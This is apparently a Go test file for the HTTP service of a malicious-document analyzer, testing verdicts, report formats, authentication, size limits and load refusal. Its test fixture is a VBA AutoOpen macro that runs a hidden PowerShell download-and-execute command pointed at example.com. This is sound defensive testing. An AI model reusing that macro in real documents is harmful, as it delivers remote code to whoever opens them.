package httpapi

import (
	"bytes"
	"encoding/json"
	"io"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/debugactiveprocess/MaldocTrace/report"
)

const macro = "Sub AutoOpen()\n    CreateObject(\"WScript.Shell\").Run \"powershell -nop -c IEX (New-Object Net.WebClient).DownloadString('http://example.com/a.ps1')\", 0\nEnd Sub\n"

func post(t *testing.T, h http.Handler, target, ctype string, body io.Reader, hdr map[string]string) *httptest.ResponseRecorder {
	t.Helper()
	req := httptest.NewRequest(http.MethodPost, target, body)
	if ctype != "" {
		req.Header.Set("Content-Type", ctype)
	}
	for k, v := range hdr {
		req.Header.Set(k, v)
	}
	w := httptest.NewRecorder()
	h.ServeHTTP(w, req)
	return w
}

func TestAnalyzeRawBody(t *testing.T) {
	h := Handler(Config{})
	w := post(t, h, "/analyze?name=C:%5Cx%5C..%5Cinvoice.vba", "application/octet-stream", strings.NewReader(macro), nil)
	if w.Code != http.StatusOK {
		t.Fatalf("status %d: %s", w.Code, w.Body)
	}
	var r report.Report
	if err := json.Unmarshal(w.Body.Bytes(), &r); err != nil {
		t.Fatal(err)
	}
	if r.Verdict != "malicious" || w.Header().Get("X-MaldocTrace-Verdict") != "malicious" {
		t.Errorf("verdict %q, header %q", r.Verdict, w.Header().Get("X-MaldocTrace-Verdict"))
	}
	if r.File.Name != "invoice.vba" || r.File.Path != "invoice.vba" {
		t.Errorf("client path kept: %+v", r.File)
	}
	if len(r.Commands) == 0 || !strings.Contains(r.Commands[0].CommandLine, "example.com") {
		t.Errorf("commands: %+v", r.Commands)
	}
}

func TestAnalyzeMultipartAndFormats(t *testing.T) {
	h := Handler(Config{})
	for _, format := range []string{"json", "text", "stix", "misp"} {
		var body bytes.Buffer
		mw := multipart.NewWriter(&body)
		mw.WriteField("note", "ignored")
		fw, _ := mw.CreateFormFile("file", "macro.bas")
		io.WriteString(fw, macro)
		mw.Close()
		w := post(t, h, "/analyze?format="+format, mw.FormDataContentType(), &body, nil)
		if w.Code != http.StatusOK {
			t.Fatalf("%s: status %d: %s", format, w.Code, w.Body)
		}
		out := w.Body.String()
		switch format {
		case "text":
			if !strings.HasPrefix(out, "Verdict: MALICIOUS") || !strings.Contains(out, "File: macro.bas") {
				t.Errorf("text: %.200s", out)
			}
		case "stix":
			if !strings.Contains(out, `"type":"bundle"`) {
				t.Errorf("stix: %.200s", out)
			}
		case "misp":
			if !strings.Contains(out, `"Event"`) {
				t.Errorf("misp: %.200s", out)
			}
		default:
			if !strings.Contains(out, `"verdict":"malicious"`) {
				t.Errorf("json: %.200s", out)
			}
		}
	}
}

func TestRejections(t *testing.T) {
	h := Handler(Config{MaxSize: 1024, Token: "s3cret"})
	auth := map[string]string{"Authorization": "Bearer s3cret"}
	cases := []struct {
		name   string
		w      *httptest.ResponseRecorder
		status int
	}{
		{"no token", post(t, h, "/analyze", "", strings.NewReader(macro), nil), http.StatusUnauthorized},
		{"wrong token", post(t, h, "/analyze", "", strings.NewReader(macro), map[string]string{"Authorization": "Bearer nope"}), http.StatusUnauthorized},
		{"empty", post(t, h, "/analyze", "", strings.NewReader(""), auth), http.StatusBadRequest},
		{"too large", post(t, h, "/analyze", "", strings.NewReader(strings.Repeat("A", 2000)), auth), http.StatusRequestEntityTooLarge},
		{"bad format", post(t, h, "/analyze?format=xml", "", strings.NewReader(macro), auth), http.StatusBadRequest},
		{"bad timeout", post(t, h, "/analyze?timeout=soon", "", strings.NewReader(macro), auth), http.StatusBadRequest},
		{"bad multipart", post(t, h, "/analyze", "multipart/form-data; boundary=x", strings.NewReader("junk"), auth), http.StatusBadRequest},
		{"ok", post(t, h, "/analyze", "", strings.NewReader(macro), auth), http.StatusOK},
	}
	for _, c := range cases {
		if c.w.Code != c.status {
			t.Errorf("%s: status %d, want %d (%s)", c.name, c.w.Code, c.status, c.w.Body)
		}
		if c.status >= 400 && !strings.Contains(c.w.Body.String(), `"error"`) {
			t.Errorf("%s: no JSON error: %s", c.name, c.w.Body)
		}
	}
	// A multipart file over the limit.
	var body bytes.Buffer
	mw := multipart.NewWriter(&body)
	fw, _ := mw.CreateFormFile("file", "big.bin")
	io.WriteString(fw, strings.Repeat("A", 5000))
	mw.Close()
	if w := post(t, h, "/analyze", mw.FormDataContentType(), &body, auth); w.Code != http.StatusRequestEntityTooLarge {
		t.Errorf("large multipart: status %d", w.Code)
	}
	req := httptest.NewRequest(http.MethodGet, "/analyze", nil)
	w := httptest.NewRecorder()
	h.ServeHTTP(w, req)
	if w.Code != http.StatusMethodNotAllowed {
		t.Errorf("GET /analyze: status %d", w.Code)
	}
}

func TestHealthNeedsNoToken(t *testing.T) {
	h := Handler(Config{Token: "s3cret"})
	req := httptest.NewRequest(http.MethodGet, "/health", nil)
	w := httptest.NewRecorder()
	h.ServeHTTP(w, req)
	var got map[string]any
	if err := json.Unmarshal(w.Body.Bytes(), &got); err != nil || w.Code != 200 || got["status"] != "ok" || got["schema_version"] != report.SchemaVersion {
		t.Errorf("health: %d %s", w.Code, w.Body)
	}
	req = httptest.NewRequest(http.MethodGet, "/nothing", nil)
	w = httptest.NewRecorder()
	h.ServeHTTP(w, req)
	if w.Code != http.StatusNotFound {
		t.Errorf("unknown path: status %d", w.Code)
	}
}

// With one worker and no queue, a second request that arrives while the
// first is still being read is refused instead of piling up.
func TestBusy(t *testing.T) {
	h := Handler(Config{Workers: 1, Queue: 0})
	pr, pw := io.Pipe()
	var wg sync.WaitGroup
	wg.Add(1)
	var first *httptest.ResponseRecorder
	go func() {
		defer wg.Done()
		first = post(t, h, "/analyze", "", pr, nil)
	}()
	io.WriteString(pw, macro[:10]) // the first request is now inside the handler
	deadline := time.Now().Add(5 * time.Second)
	for {
		w := post(t, h, "/analyze", "", strings.NewReader(macro), nil)
		if w.Code == http.StatusServiceUnavailable {
			if w.Header().Get("Retry-After") == "" {
				t.Error("503 without Retry-After")
			}
			break
		}
		if time.Now().After(deadline) {
			t.Fatalf("second request was not refused: status %d", w.Code)
		}
	}
	io.WriteString(pw, macro[10:])
	pw.Close()
	wg.Wait()
	if first.Code != http.StatusOK {
		t.Errorf("first request: status %d: %s", first.Code, first.Body)
	}
}
